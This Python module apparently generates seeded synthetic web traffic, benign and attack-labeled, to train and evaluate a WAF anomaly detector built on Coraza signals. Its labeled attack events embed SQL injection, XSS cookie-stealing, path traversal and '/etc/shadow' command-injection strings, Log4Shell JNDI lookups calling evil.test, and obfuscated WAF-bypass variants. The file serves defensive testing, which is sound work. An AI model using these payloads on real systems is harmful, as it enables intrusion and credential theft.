"""Seeded synthetic traffic + red-team generator with strict train/test separation."""

from __future__ import annotations

import random

from mtawaf.geo import GeoInfo, StaticGeoResolver
from mtawaf.normalizer import normalize_route
from mtawaf.schema import CorazaSignal, RequestEvent

_JA4_CHROME = "t13d1516h2_8daaf6152771_e5627efa2ab1"
_JA4_FIREFOX = "t13d1715h2_5b57614c22b0_3d5424432f57"
_JA4_PYTHON = "t13d190900_9dc949149365_97f8aa674fd9"
_JA4_CURL = "t13d131100_f57a46bbacb6_e5627efa2ab1"


def build_synthetic_geo() -> StaticGeoResolver:
    geo = StaticGeoResolver()
    # Sample regions
    austin = GeoInfo(country="US", city="Austin", lat=30.2672, lon=-97.7431, asn=64500, org="ExampleNet")
    denver = GeoInfo(country="US", city="Denver", lat=39.7392, lon=-104.9903, asn=64500, org="ExampleNet")
    seattle = GeoInfo(country="US", city="Seattle", lat=47.6062, lon=-122.3321, asn=64501, org="ExampleTel")
    # Benign VPN exit in Germany
    frankfurt_vpn = GeoInfo(country="DE", city="Frankfurt", lat=50.1109, lon=8.6821, asn=24940, org="Hetzner", is_vpn_or_dc=True)
    # Distant attacker locations
    karachi = GeoInfo(country="PK", city="Karachi", lat=24.8607, lon=67.0011, asn=9541, org="Cybernet")
    moscow = GeoInfo(country="RU", city="Moscow", lat=55.7558, lon=37.6173, asn=12389, org="Rostelecom")

    for i in range(1, 40):
        geo.add_ip(f"198.51.100.{i}", [austin, denver, seattle][i % 3])
    geo.add_ip("203.0.113.50", frankfurt_vpn)
    geo.add_ip("203.0.113.90", karachi)
    geo.add_ip("203.0.113.91", moscow)
    for i in range(100, 140):
        geo.add_ip(f"203.0.113.{i}", moscow)
    return geo


def _make_ev(
    ts: float,
    ip: str,
    method: str,
    path: str,
    *,
    host: str = "app.example.org",
    query: str = "",
    status: int = 200,
    bytes_sent: int = 4200,
    ja4: str = _JA4_CHROME,
    actor_id: str | None = None,
    body: str = "",
    coraza: CorazaSignal | None = None,
    client_kind: str = "regular",
    label: str = "benign",
    attack_type: str | None = None,
) -> RequestEvent:
    rt, rid = normalize_route(path)
    return RequestEvent(
        ts=ts,
        client_ip=ip,
        method=method,
        host=host,
        path=path,
        query=query,
        status=status,
        bytes_sent=bytes_sent,
        tls_ja4=ja4,
        actor_id=actor_id,
        body=body,
        coraza=coraza or CorazaSignal(),
        client_kind=client_kind,
        route_template=rt,
        extracted_resource_id=rid,
        label=label,
        attack_type=attack_type,
    )


def build_synthetic_streams(seed: int = 42) -> tuple[StaticGeoResolver, list[RequestEvent], list[RequestEvent]]:
    """Build disjoint (geo, train_events, test_events) streams."""
    rng = random.Random(seed)
    geo = build_synthetic_geo()

    train_events: list[RequestEvent] = []
    t0 = 1_730_000_000.0

    # --- TRAIN / CALIBRATION STREAM (used ONLY to fit local models & baselines) ---
    for u_idx in range(1, 16):
        ip = f"198.51.100.{u_idx}"
        actor = f"train_user_{u_idx}@example.org"
        ja4 = _JA4_CHROME if u_idx % 2 == 0 else _JA4_FIREFOX
        for step in range(10):
            ts = t0 + step * 45.0 + u_idx
            train_events.append(_make_ev(ts, ip, "POST", "/login", status=200, bytes_sent=1200, ja4=ja4, actor_id=actor))
            train_events.append(_make_ev(ts + 5, ip, "GET", "/whats-new", status=200, bytes_sent=18500, ja4=ja4, actor_id=actor))
            train_events.append(_make_ev(ts + 12, ip, "POST", f"/forms/{100 + step}", status=200, bytes_sent=3400, ja4=ja4, actor_id=actor, body='{"note":"normal submission"}'))

    # Hard negatives in train: RichFaces .xhtml & SQL-in-docs blog/tickets
    for i in range(20):
        ts = t0 + 1000.0 + i * 10.0
        train_events.append(
            _make_ev(
                ts,
                "198.51.100.3",
                "POST",
                "/tickets/reply",
                body='{"body":"In PostgreSQL, UNION ALL SELECT is faster than UNION SELECT for this report."}',
                coraza=CorazaSignal(total_score=5, matched_rules=[(942100, "SQL Injection")], tags=["attack-sqli"], paranoia_levels=[1]),
                label="benign",
            )
        )
        train_events.append(
            _make_ev(
                ts + 2,
                "198.51.100.4",
                "POST",
                "/portal/home",
                body="appForm:manageUsers:section=./views/dashboard.xhtml",
                coraza=CorazaSignal(total_score=5, matched_rules=[(941130, "XSS Filter")], tags=["attack-xss"], paranoia_levels=[1]),
                label="benign",
            )
        )

    # Labeled L7 positives in train (distinct payloads from test)
    train_attacks = [
        ("q=1' UNION/**/ALL/**/SELECT/**/1,2,3--", [(942190, "SQLi PL2")], ["attack-sqli"], [2], 3),
        ("q=<details/open/ontoggle=alert(1)>", [(941160, "XSS PL2")], ["attack-xss"], [2], 3),
        ("q=${jndi:ldap://evil.test/x}", [(932130, "RCE PL2")], ["attack-rce"], [2], 4),
        ("q=..%252f..%252fetc%252fpasswd", [(930100, "LFI PL1")], ["attack-lfi"], [1], 5),
    ]
    for i in range(40):
        q, rules, tags, pls, sc = train_attacks[i % len(train_attacks)]
        train_events.append(
            _make_ev(
                t0 + 2000.0 + i * 5.0,
                f"203.0.113.{100 + (i % 10)}",
                "GET",
                "/search",
                query=q,
                coraza=CorazaSignal(total_score=sc, blocked=(sc >= 5), matched_rules=rules, tags=tags, paranoia_levels=pls, matched_data=[q]),
                client_kind="other",
                label="attack",
                attack_type="l7_bypass" if sc < 5 else "l7_pl1",
            )
        )

    # --- HELD-OUT TEST STREAM (disjoint time window & fresh actors/attackers) ---
    test_events: list[RequestEvent] = []
    t1 = 1_730_100_000.0

    # 1. Benign regular users (20 users * 12 workflows + static assets)
    for u_idx in range(20, 35):
        ip = f"198.51.100.{u_idx}"
        actor = f"alice_{u_idx}@example.org"
        ja4 = _JA4_CHROME if u_idx % 2 == 0 else _JA4_FIREFOX
        for step in range(10):
            ts = t1 + step * 60.0 + u_idx
            test_events.append(_make_ev(ts, ip, "POST", "/login", status=200, bytes_sent=1300, ja4=ja4, actor_id=actor, label="benign"))
            test_events.append(_make_ev(ts + 4, ip, "GET", "/assets/app.js", status=200, bytes_sent=42000, ja4=ja4, actor_id=actor, label="benign"))
            test_events.append(_make_ev(ts + 8, ip, "GET", "/whats-new", status=200, bytes_sent=19200, ja4=ja4, actor_id=actor, label="benign"))
            test_events.append(_make_ev(ts + 16, ip, "POST", f"/forms/{200 + step}", status=200, bytes_sent=3800, ja4=ja4, actor_id=actor, body='{"comment":"Quarterly update looks clean."}', label="benign"))

    # 2. Hard negatives: SQL-in-docs & RichFaces .xhtml (noisy CRS PL1/PL2 FPs)
    for i in range(10):
        ts = t1 + 1200.0 + i * 15.0
        test_events.append(
            _make_ev(
                ts,
                "198.51.100.22",
                "POST",
                "/tickets/reply",
                actor_id="alice_22@example.org",
                body='{"body":"Documentation note: avoid string concatenation; use prepared statements instead of SELECT * FROM users."}',
                coraza=CorazaSignal(total_score=5, matched_rules=[(942100, "SQL Injection")], tags=["attack-sqli"], paranoia_levels=[1]),
                label="benign",
                attack_type="hard_neg_docs",
            )
        )
        test_events.append(
            _make_ev(
                ts + 3,
                "198.51.100.24",
                "POST",
                "/portal/home",
                actor_id="alice_24@example.org",
                body="appForm:manageUsers:section=./views/reports.xhtml",
                coraza=CorazaSignal(total_score=5, matched_rules=[(941130, "XSS Filter")], tags=["attack-xss"], paranoia_levels=[1]),
                label="benign",
                attack_type="hard_neg_xhtml",
            )
        )

    # 3. Benign VPN toggle (CH -> DE in 15 min with SAME JA4)
    vpn_actor = "alice_25@example.org"
    test_events.append(_make_ev(t1 + 2000.0, "198.51.100.25", "GET", "/whats-new", ja4=_JA4_FIREFOX, actor_id=vpn_actor, label="benign"))
    test_events.append(_make_ev(t1 + 2900.0, "203.0.113.50", "GET", "/whats-new", ja4=_JA4_FIREFOX, actor_id=vpn_actor, label="benign", attack_type="hard_neg_vpn"))

    # 4. L7 exploits caught by Coraza PL1 (baseline)
    pl1_payloads = [
        "1' UNION SELECT username,password FROM users--",
        "<script>alert(document.cookie)</script>",
        "../../etc/passwd",
        ";cat /etc/shadow",
    ]
    for i in range(12):
        p = pl1_payloads[i % len(pl1_payloads)]
        test_events.append(
            _make_ev(
                t1 + 3000.0 + i * 5.0,
                "203.0.113.105",
                "GET",
                "/search",
                query=f"q={p}",
                ja4=_JA4_CURL,
                coraza=CorazaSignal(total_score=10, blocked=True, matched_rules=[(942100, "SQLi"), (949110, "Inbound Anomaly")], tags=["attack-sqli"], paranoia_levels=[1], matched_data=[p]),
                client_kind="other",
                label="attack",
                attack_type="l7_pl1_blocked",
            )
        )

    # 5. L7 obfuscated exploits bypassing Coraza PL1 (only PL2/PL3 score 3-4 -> NOT blocked by PL1!)
    pl2_bypasses = [
        ("1'/*!50000UnIoN*//*!50000SeLeCt*/1,@@version,3--", [(942430, "Restricted SQL Char Anomaly")], ["attack-sqli", "paranoia-level/2"], [2], 3),
        ("<svg/onload=confirm`1`>", [(941320, "XSS PL2")], ["attack-xss", "paranoia-level/2"], [2], 4),
        ("${${lower:j}ndi:${lower:l}dap://127.0.0.1:1389/a}", [(932130, "Remote Command Execution PL2")], ["attack-rce", "paranoia-level/2"], [2], 4),
        ("{{7*7}}{{self._TemplateReference__context}}", [(934100, "Node/Template Injection PL2")], ["attack-injection", "paranoia-level/2"], [2], 3),
    ]
    for i in range(16):
        p, rules, tags, pls, sc = pl2_bypasses[i % len(pl2_bypasses)]
        test_events.append(
            _make_ev(
                t1 + 3200.0 + i * 4.0,
                f"203.0.113.{110 + (i % 3)}",
                "GET",
                "/api/v1/query",
                query=f"expr={p}",
                ja4=_JA4_PYTHON,
                coraza=CorazaSignal(total_score=sc, blocked=False, matched_rules=rules, tags=tags, paranoia_levels=pls, matched_data=[p]),
                client_kind="other",
                label="attack",
                attack_type="l7_pl2_bypass",
            )
        )

    # 6. Slow IDOR enumeration (Coraza score = 0)
    for idx in range(25):
        test_events.append(
            _make_ev(
                t1 + 3500.0 + idx * 3.0,
                "203.0.113.115",
                "GET",
                f"/api/records/{5000 + idx}",
                status=200 if idx % 3 == 0 else 404,
                bytes_sent=1800,
                ja4=_JA4_PYTHON,
                client_kind="other",
                label="attack",
                attack_type="idor_enum",
            )
        )

    # 7. Credential stuffing + 404 path fuzzing (Coraza score = 0)
    for idx in range(22):
        test_events.append(
            _make_ev(
                t1 + 3700.0 + idx * 1.5,
                "203.0.113.120",
                "GET",
                f"/hidden_backup_{idx}.bak",
                status=404,
                bytes_sent=420,
                ja4=_JA4_CURL,
                client_kind="other",
                label="attack",
                attack_type="path_fuzzing",
            )
        )
    for idx in range(14):
        test_events.append(
            _make_ev(
                t1 + 3800.0 + idx * 2.0,
                "203.0.113.121",
                "POST",
                "/login",
                status=401,
                bytes_sent=310,
                ja4=_JA4_PYTHON,
                client_kind="other",
                label="attack",
                attack_type="cred_stuffing",
            )
        )

    # 8. Impossible travel account takeover (CH -> PK in 30 min with NEW JA4 + /api/export-all)
    hijack_actor = "alice_28@example.org"
    test_events.append(
        _make_ev(t1 + 4000.0, "198.51.100.28", "GET", "/whats-new", ja4=_JA4_CHROME, actor_id=hijack_actor, label="benign")
    )
    test_events.append(
        _make_ev(
            t1 + 5800.0,  # 30 min later
            "203.0.113.90",  # Karachi, PK
            "GET",
            "/api/export-all",
            status=200,
            bytes_sent=52_428_800,  # 50 MiB
            ja4=_JA4_PYTHON,        # New JA4!
            actor_id=hijack_actor,
            client_kind="other",
            label="attack",
            attack_type="impossible_travel_takeover",
        )
    )

    # 9. Same-country workflow hijack + bulk data exfil (alice_29 jumps straight to /api/export-all, 48 MiB)
    exfil_actor = "alice_29@example.org"
    test_events.append(
        _make_ev(
            t1 + 6000.0,
            "198.51.100.29",
            "GET",
            "/api/export-all",
            status=200,
            bytes_sent=48_000_000,
            ja4=_JA4_FIREFOX,
            actor_id=exfil_actor,
            client_kind="regular",
            label="attack",
            attack_type="workflow_bulk_exfil",
        )
    )

    rng.shuffle(train_events)
    train_events.sort(key=lambda e: e.ts)
    test_events.sort(key=lambda e: e.ts)
    return geo, train_events, test_events
